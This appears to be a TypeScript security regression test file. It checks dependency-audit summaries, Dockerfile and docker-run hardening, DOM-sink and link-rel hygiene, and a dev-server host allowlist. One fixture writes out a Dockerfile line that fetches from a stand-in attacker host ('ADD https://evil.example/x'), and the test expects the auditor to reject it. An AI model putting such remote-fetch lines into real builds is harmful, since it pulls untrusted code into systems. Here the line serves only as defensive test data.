/* Domain 12b: this round's security regressions.
 * Covers dependency audit summaries (0574/0575), container hardening (0595),
 * and DOM-sink/rel hygiene in the files this worker owns (0556/0560). */
import test from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { REPO_ROOT } from './domain18-helpers.ts';
import { normalizeAuditSeverity, summarizeCargoAudit, summarizeNpmAudit } from '../scripts/audit-dependencies.ts';
import { auditDockerfile, auditDockerRunCommand } from '../scripts/check-container-hardening.ts';
import { evaluateHostAllowlist } from '../scripts/check-host-allowlist.ts';

test('0574: npm audit JSON is summarized by severity with high/critical blocking', () => {
  const json = {
    vulnerabilities: {
      lodash: { severity: 'high', via: [{ title: 'Prototype Pollution', url: 'https://example.com/lodash' }], range: '<4.17.21', fixAvailable: true },
      vite: { severity: 'moderate', via: ['advisory'], range: '<5', fixAvailable: false },
      bad: { severity: 'critical', via: [{ title: 'Remote code execution' }], range: '*', fixAvailable: false }
    }
  };
  const summary = summarizeNpmAudit(json);
  assert.equal(summary.total, 3);
  assert.equal(summary.bySeverity.critical, 1);
  assert.equal(summary.bySeverity.high, 1);
  assert.equal(summary.bySeverity.moderate, 1);
  assert.equal(summary.blocking.length, 2);
  assert.equal(summary.blocking.some((a) => a.name === 'lodash' && a.url === 'https://example.com/lodash'), true);
  assert.equal(summarizeNpmAudit(json, 'critical').blocking.length, 1);
  assert.equal(summarizeNpmAudit({}).blocking.length, 0);
});

test('0575: cargo audit JSON is summarized and unstated severities fail safe', () => {
  const json = {
    vulnerabilities: {
      found: true,
      count: 2,
      list: [
        { advisory: { id: 'RUSTSEC-2024-0001', title: 'Use after free', package: 'foo', severity: 'high', url: 'https://rustsec.org/advisories/RUSTSEC-2024-0001' }, package: { name: 'foo', version: '1.0.0' } },
        { advisory: { id: 'RUSTSEC-2024-0002', title: 'Unsound API', package: 'bar' }, package: { name: 'bar', version: '2.0.0' } }
      ]
    }
  };
  const summary = summarizeCargoAudit(json);
  assert.equal(summary.total, 2);
  assert.equal(summary.bySeverity.high, 2, 'missing severity defaults to high');
  assert.equal(summary.blocking.length, 2);
  assert.equal(summary.blocking[0]?.ecosystem, 'cargo');
  assert.equal(summarizeCargoAudit({}).total, 0);
  assert.equal(normalizeAuditSeverity('medium'), 'moderate');
  assert.equal(normalizeAuditSeverity('nonsense'), 'high');
});

test('0595: Dockerfile audit requires a non-root runtime user and rejects unsafe build patterns', () => {
  const good = [
    'FROM node:22-alpine AS build',
    'RUN npm ci',
    'FROM node:22-alpine AS runtime',
    'USER node',
    'HEALTHCHECK CMD node -e "process.exit(0)"'
  ].join('\n');
  const report = auditDockerfile(good);
  assert.equal(report.ok, true);
  assert.equal(report.finalStageUser, 'node');

  const missingUser = auditDockerfile('FROM node:22-alpine\nRUN npm ci\n');
  assert.equal(missingUser.ok, false);
  assert.match(missingUser.errors.join(' '), /no USER/i);

  const rootUser = auditDockerfile('FROM node:22-alpine\nUSER root\n');
  assert.equal(rootUser.ok, false);
  assert.match(rootUser.errors.join(' '), /root/i);

  const remoteAdd = auditDockerfile('FROM node:22-alpine\nADD https://evil.example/x /x\nUSER node\n');
  assert.match(remoteAdd.errors.join(' '), /Remote ADD/i);

  const real = auditDockerfile(readFileSync(join(REPO_ROOT, 'Dockerfile'), 'utf8'));
  assert.equal(real.ok, true, real.errors.join(' '));
  assert.equal(real.finalStageUser, 'node');
  assert.deepEqual(real.warnings, [], 'Dockerfile documents the hardened run command');
});

test('0595: docker run audit flags privileged containers and missing read-only rootfs', () => {
  assert.equal(auditDockerRunCommand('docker run --rm -p 8080:8080 schemarick').ok, false);
  const hardened = auditDockerRunCommand(
    'docker run --rm --read-only --tmpfs /tmp --cap-drop=ALL --security-opt=no-new-privileges --pids-limit=128 --memory=512m schemarick'
  );
  assert.equal(hardened.ok, true, hardened.errors.join(' '));
  assert.deepEqual(hardened.warnings, []);
  assert.equal(auditDockerRunCommand('docker run --privileged --read-only schemarick').ok, false);
  assert.equal(auditDockerRunCommand('docker run --read-only --user root schemarick').ok, false);
  assert.equal(auditDockerRunCommand('podman run --read-only x').ok, false);

  const ci = readFileSync(join(REPO_ROOT, '.github', 'workflows', 'ci.yml'), 'utf8');
  const runLine = ci.split(/\r?\n/).find((line) => /docker run -d --name schemarick-ci/.test(line));
  assert.ok(runLine, 'ci.yml starts the container');
  const deployed = auditDockerRunCommand(runLine.trim());
  assert.equal(deployed.ok, true, deployed.errors.join(' '));
  assert.deepEqual(deployed.warnings, [], 'CI runs the container read-only with dropped capabilities and resource limits');
});

test('0556/0560: owned views have no HTML sinks and every new-tab link carries noopener noreferrer', () => {
  const app = readFileSync(join(REPO_ROOT, 'src', 'App.tsx'), 'utf8');
  assert.equal(/dangerouslySetInnerHTML/.test(app), false, 'App.tsx must not use dangerouslySetInnerHTML');
  const blankLines = app.split(/\r?\n/).filter((line) => line.includes('target="_blank"'));
  assert.ok(blankLines.length >= 1, 'expected at least one new-tab link in App.tsx');
  for (const line of blankLines) assert.match(line, /rel="noopener noreferrer"/, line.slice(0, 160));

  const article = readFileSync(join(REPO_ROOT, 'src', 'app', 'ArticleView.tsx'), 'utf8');
  assert.equal(/dangerouslySetInnerHTML/.test(article), false, 'ArticleView.tsx must not use dangerouslySetInnerHTML');
});

test('0553/0593 docs: header, HSTS, and host-allowlist policy is documented', () => {
  const doc = join(REPO_ROOT, 'docs', 'security', 'TRANSPORT-HEADERS.md');
  assert.equal(existsSync(doc), true);
  const text = readFileSync(doc, 'utf8');
  assert.match(text, /Strict-Transport-Security/);
  assert.match(text, /frame-ancestors 'none'/);
  assert.match(text, /allowedHosts/);
  assert.match(text, /--read-only/);
});

test('0594: allowedHosts policy flags permissive dev-server configs', () => {
  assert.equal(evaluateHostAllowlist('server: { allowedHosts: true }').ok, false);
  assert.equal(evaluateHostAllowlist("allowedHosts: ['*']").ok, false);
  assert.equal(evaluateHostAllowlist("server: { allowedHosts: ['localhost', '127.0.0.1', '[::1]'] }").ok, true);
  assert.equal(evaluateHostAllowlist("allowedHosts: ['localhost', 'evil.example.com']").findings.some((f) => f.id === 'allowed-hosts-public'), true);
  assert.equal(evaluateHostAllowlist("server: { host: '0.0.0.0', allowedHosts: ['localhost'] }").findings.some((f) => f.id === 'bind-all-interfaces'), true);

  const current = evaluateHostAllowlist(readFileSync(join(REPO_ROOT, 'vite.config.mjs'), 'utf8'));
  assert.equal(current.ok, true, 'current config restricts allowedHosts to local hosts');
  assert.equal(current.findings.some((f) => f.id === 'allowed-hosts-true'), false);
  assert.equal(current.findings.some((f) => f.id === 'allowed-hosts-public'), false);
  assert.ok(current.findings.some((f) => f.id === 'bind-all-interfaces'), '0.0.0.0 binding for LAN hardware testing stays tracked');
});
